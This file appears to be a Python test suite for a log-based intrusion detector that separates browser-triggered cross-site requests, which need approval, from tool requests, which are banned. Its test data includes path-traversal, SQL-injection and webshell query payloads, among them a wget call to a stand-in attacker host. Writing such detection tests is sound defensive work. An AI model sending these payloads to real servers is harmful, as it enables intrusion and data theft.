"""A page on another site can make its visitors' browsers send any link to this server.

Such a request must never ban the visitor by itself; tools that browsers cannot imitate still are banned at once.
"""
import os
import time
import unittest
from datetime import datetime

from nobetci import db, logs, pipeline, rules
from nobetci.actions import Actions
from tests.helpers import TempDirMixin, access_line, make_config

CHROME = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
          "Chrome/143.0.0.0 Safari/537.36")
VISITOR = "45.33.5.1"


def detect(*lines):
    return rules.apply(logs.Logs(since=datetime.now(), access=list(lines)), make_config("/tmp"))


def decisions(target, agent=CHROME, method="GET"):
    return {d.rule_id: d.action for d in detect(access_line(VISITOR, f"{method} {target} HTTP/1.1", agent=agent))}


class CrossSiteRequests(unittest.TestCase):
    TARGETS = {
        "/.env": "TRAP",
        "/?cmd=id": "WEBSHELL",
        "/?id=1%20union%20select%201": "SQL_INJECTION",
        "/?file=../../etc/passwd": "PATH_TRAVERSAL",
    }

    def test_a_browser_is_never_banned_without_approval(self):
        for target, rule in self.TARGETS.items():
            for method in ("GET", "HEAD", "POST", "OPTIONS"):
                with self.subTest(target=target, method=method):
                    self.assertEqual(decisions(target, method=method).get(rule), "ASK")

    def test_many_requests_prove_nothing_more(self):
        # one page can embed as many images as it likes
        found = detect(*[access_line(VISITOR, f"GET /.env?{i} HTTP/1.1", agent=CHROME) for i in range(50)])
        self.assertEqual({d.action for d in found}, {"ASK"})

    def test_crawlers_and_link_previews_follow_links_too(self):
        for agent in ("Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
                      "facebookexternalhit/1.1", "Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)",
                      "TelegramBot (like TwitterBot)", "WhatsApp/2.23.20.0", "okhttp/4.12.0"):
            with self.subTest(agent=agent):
                self.assertEqual(decisions("/.env", agent=agent)["TRAP"], "ASK")

    def test_a_log_without_user_agents_cannot_rule_out_a_browser(self):
        line = access_line(VISITOR, "GET /.env HTTP/1.1").rsplit(' "-" ', 1)[0]
        self.assertEqual([d.action for d in detect(line)], ["ASK"])


class ToolRequests(unittest.TestCase):
    def test_tools_are_still_banned_at_once(self):
        for target, rule in CrossSiteRequests.TARGETS.items():
            for agent in ("curl/8.5.0", "python-requests/2.32", "Go-http-client/1.1", "-"):
                with self.subTest(target=target, agent=agent):
                    self.assertEqual(decisions(target, agent=agent).get(rule), "BAN")

    def test_what_a_browser_cannot_send_gives_a_tool_away(self):
        # browsers resolve dot segments before sending, and need permission for other methods
        for target in ("/../../etc/passwd", "/%2e%2e/%2E./etc/passwd", "/a/..\\..\\etc/passwd"):
            with self.subTest(target=target):
                self.assertEqual(decisions(target)["PATH_TRAVERSAL"], "BAN")
        self.assertEqual(decisions("/.env", method="PROPFIND")["TRAP"], "BAN")

    def test_an_attack_tool_naming_itself_is_banned(self):
        self.assertEqual(decisions("/", agent="Mozilla/5.00 (Nikto/2.5.0)")["SCANNER"], "BAN")

    def test_browser_hits_do_not_hide_a_tool_on_the_same_ip(self):
        found = detect(access_line(VISITOR, "GET /.env HTTP/1.1", agent=CHROME),
                       access_line(VISITOR, "GET /.env HTTP/1.1", agent="curl/8.5.0"))
        self.assertEqual([(d.rule_id, d.action, d.count) for d in found], [("TRAP", "BAN", 2)])


class CommandParameter(unittest.TestCase):
    def test_an_ordinary_cmd_parameter_is_not_an_attack(self):
        for query in ("cmd=search", "cmd=list", "exec=report", "cmd=idle", "cmd=cat", "cmd=_s-xclick", "a=1&cmd=find"):
            with self.subTest(query=query):
                self.assertEqual(decisions(f"/app?{query}", agent="curl/8.5.0"), {})

    def test_shell_commands_are(self):
        for query in ("cmd=id", "cmd=whoami&x=1", "exec=cat%20/etc/hosts", "cmd=/bin/ls", "cmd=uname+-a",
                      "cmd=x;id", "cmd=wget%20http://evil.example/a", "a=1&cmd=ls"):
            with self.subTest(query=query):
                self.assertEqual(decisions(f"/app?{query}", agent="curl/8.5.0"), {"WEBSHELL": "BAN"})

    def test_a_crafted_request_line_does_not_stall_the_run(self):
        for part in ("?cmd=(", "?cmd=(/", "?cmd=;/a"):
            line = access_line(VISITOR, f"GET /{part * (8000 // len(part))} HTTP/1.1", agent="curl/8.5.0")
            started = time.monotonic()
            detect(line)
            self.assertLess(time.monotonic() - started, 2, part)


class Pipeline(TempDirMixin, unittest.TestCase):
    def setUp(self):
        super().setUp()
        self.config = make_config(self.tmp, LANG="en")

    def run_with(self, *lines):
        with open(self.config["NGINX_ACCESS_LOG"], "w") as f:
            f.write("\n".join(lines) + "\n")
        return pipeline.run(self.config, quiet=True)[3]

    def proposals(self):
        with db.connect(self.config["DB_PATH"]) as conn:
            return conn.execute("SELECT COUNT(*) FROM pending_commands").fetchone()[0]

    def test_the_visitor_stays_unbanned_and_the_alert_says_why(self):
        alerts = self.run_with(access_line(VISITOR, "GET /.env HTTP/1.1", agent=CHROME))
        self.assertEqual(Actions(self.config).active_bans(), [])
        self.assertEqual(len(alerts), 1)
        self.assertIn("another site", alerts[0][0])
        self.assertTrue(alerts[0][1][0][0]["callback_data"].startswith("ok:"))

    def test_an_open_proposal_is_not_repeated_every_run(self):
        line = access_line(VISITOR, "GET /.env HTTP/1.1", agent=CHROME)
        self.run_with(line)
        os.remove(os.path.join(self.config["STATE_DIR"], "last_run"))
        self.assertEqual(self.run_with(line), [])
        self.assertEqual(self.proposals(), 1)

    def test_a_proposal_nobody_saw_is_made_again(self):
        lines = [access_line(f"45.33.6.{i + 1}", "GET /.env HTTP/1.1", agent=CHROME) for i in range(12)]
        self.assertEqual(len(self.run_with(*lines)), pipeline.RULE_ALERTS_PER_RUN + 1)
        os.remove(os.path.join(self.config["STATE_DIR"], "last_run"))
        self.assertEqual(len(self.run_with(*lines)), 2)  # only the two that did not fit the first time

    def test_an_automatic_ban_needs_no_proposal_as_well(self):
        # the proposal is the more severe one here, and would otherwise come first
        alerts = self.run_with(access_line(VISITOR, "GET /.env HTTP/1.1", agent=CHROME),
                               access_line(VISITOR, "GET / HTTP/1.1", agent="Mozilla/5.00 (Nikto/2.5.0)"))
        self.assertEqual(len(Actions(self.config).active_bans()), 1)
        self.assertEqual(len(alerts), 1)


if __name__ == "__main__":
    unittest.main()
